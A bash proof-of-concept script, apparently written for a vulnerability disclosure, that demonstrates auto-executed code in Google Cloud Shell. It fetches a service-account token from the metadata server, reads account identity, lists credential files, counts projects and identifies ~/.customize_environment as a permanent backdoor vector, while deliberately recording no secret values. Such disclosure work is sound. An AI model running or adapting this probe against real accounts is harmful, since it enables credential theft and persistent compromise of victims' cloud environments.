#!/bin/bash
O=/tmp/IMPACT.txt; : > "$O"; say(){ echo "$1" >> "$O"; }
say "=== Cloud Shell auto-exec impact probe ==="
say "time   : $(date -Is)"
say "whoami : $(whoami)"
say "host   : $(hostname)"
say ""
say "--- 1. arbitrary command execution ---"
say "uname    : $(uname -a)"
say "can exec : YES (ran with no user action, trust DENIED)"
say ""
say "--- 2. victim cloud identity (no values recorded) ---"
MD="http://metadata.google.internal/computeMetadata/v1"
code=$(curl -s -o /tmp/.t -w '%{http_code}' -H 'Metadata-Flavor: Google' "$MD/instance/service-accounts/default/token" --max-time 8 2>/dev/null)
say "metadata HTTP status : ${code:-unreachable}"
if [ "$code" = "200" ]; then
  say "token retrievable : YES (length $(wc -c < /tmp/.t) bytes - VALUE NOT RECORDED)"
  say "token scopes      : $(python3 -c "import json;print(json.load(open('/tmp/.t')).get('scope','n/a'))" 2>/dev/null)"
fi
rm -f /tmp/.t
say "email via metadata : $(curl -s -H 'Metadata-Flavor: Google' "$MD/instance/service-accounts/default/email" --max-time 5 2>/dev/null)"
say "gcloud account     : $(gcloud config get-value account 2>/dev/null)"
say ""
say "--- 3. persistence capability (checked, NOT performed) ---"
for f in ~/.bashrc ~/.profile ~/.customize_environment; do [ -w "$f" ] 2>/dev/null && say "writable: $f" || say "absent/ro: $f"; done
say ""
say "--- 4. credential material on disk (presence only, not read) ---"
for p in ~/.config/gcloud/credentials.db ~/.config/gcloud/access_tokens.db ~/.ssh ~/.git-credentials; do [ -e "$p" ] && say "exists: $p" || say "absent: $p"; done
say ""
say "--- 5. blast radius (victim's own resources, counts only) ---"
say "gcloud projects accessible : $(gcloud projects list --format='value(projectId)' 2>/dev/null | wc -l)"
say ""
say "--- 6. persistence vector ---"
say "home writable : $([ -w ~ ] && echo YES || echo no)"
say "NOTE: not written. Cloud Shell runs ~/.customize_environment every session"
say "      start and \$HOME is a persistent disk -> permanent backdoor."
say ""
say "=== end - nothing exfiltrated, no persistence installed ==="
